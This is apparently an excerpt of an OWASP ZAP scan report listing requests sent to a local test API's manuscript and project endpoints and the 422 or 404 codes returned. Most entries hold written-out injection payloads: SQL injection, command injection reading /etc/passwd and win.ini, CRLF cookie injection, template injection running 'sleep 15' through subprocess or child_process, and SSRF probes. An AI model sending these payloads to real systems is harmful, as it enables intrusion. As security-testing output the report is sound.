* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("MXChUCwgfAVqcfqwQiBtKQNqQfvoKZqRQIIVeKjQFwTEILVjGSgCUMmorNRJULlgQgPcynAfHrpDMyDQHHpymgOZYvJhPfwfhFRHLTTkJTjHVtptdWJLKMpTFLZssCSPxMrkUFgfeiUQVWMwyZCdDRxyJkPCrdWhByKQfDJhrqrFxyjwoxdBlEaPrDNwOtPJKyHGNJHywBtsiMKvjMkIjbKhRBbdDalMwwFkRLhAiWbKsFvoEgKNMOyqYxnhNtttgTAGiLDhmPueodIfNUfvjfQNUHdeiEPRKwRLADJKRBfWFynfvBPCwwMkxkwFLTbieiZtuetJJnyfAUaOKfqPVMvkZRXWMGGKSEVOxqkbbocfZYihGoCYrxlrnQbRutNMFlAhDMNkcGZneXmaLZnoVlPyZAHLpjQLfwZdNjlgudkbYbQuMPdtXIWTNDLUuQAAaeLlijNZaTAFvZbnNgTSSLjEkKsOvRGScZXtZSIuGCeHMMpVFXsdUrGyKbCiOmP)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("Set-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("URL='http://3961648764233203994.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\"+response.write(337,497*85,916)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("any?\nSet-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("any?\r\nSet-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("any?\r\nSet-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("any\nSet-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("any\r\nSet-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("any\r\nSet-cookie: Tamper=8956ffa2-03d4-43af-af0c-a32770d12fb1\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("http://\\3961648764233203994.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("https://3961648764233203994%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("https://3961648764233203994.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("https://3961648764233203994.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("https://\\3961648764233203994.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("response.write(337,497*85,916)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj 6307*3619 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj#set($x=8719*7359)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj#{4870*3107}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj${2861*3115}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj<%=8268*7066%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj<p th:text=\"${6459*4107}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{#7972*4334}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{5119*5831}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{@3035*6817}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{@math key=\"1359\" method=\"multiply\" operand=\"8195\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{{6621*8031}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{{91700|add:82520}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{{=7053*8826}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("zj{{print \"4650\" \"2953\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file ()(multipart:file)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file/ ()(multipart:file)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id ()({title,description,members:[{}],units:[{}]})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/ ()({title,description,members:[{}],units:[{}]})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("#{%x(sleep 15)}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("'(")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("+response.write({0}*{1})+")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("3961648764233203994.owasp.org")`
  * Method: `PUT`
